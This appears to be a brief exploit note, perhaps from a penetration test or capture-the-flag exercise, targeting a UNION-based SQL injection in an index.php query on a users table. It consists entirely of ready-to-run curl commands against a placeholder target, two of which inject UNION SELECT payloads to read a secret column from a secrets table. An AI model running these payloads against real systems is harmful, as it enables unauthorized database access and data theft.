# UNION-based SQL Injection — sink: index.php:18 (`SELECT username, email FROM users WHERE id = $id`)

## Quick Commands
```bash
curl "http://TARGET_URL/?id=1"
curl "http://TARGET_URL/?id=1%20UNION%20SELECT%20NULL,secret%20FROM%20secrets--%20-"
curl "http://TARGET_URL/?id=-1%20UNION%20SELECT%20'leak',secret%20FROM%20secrets--%20-"
```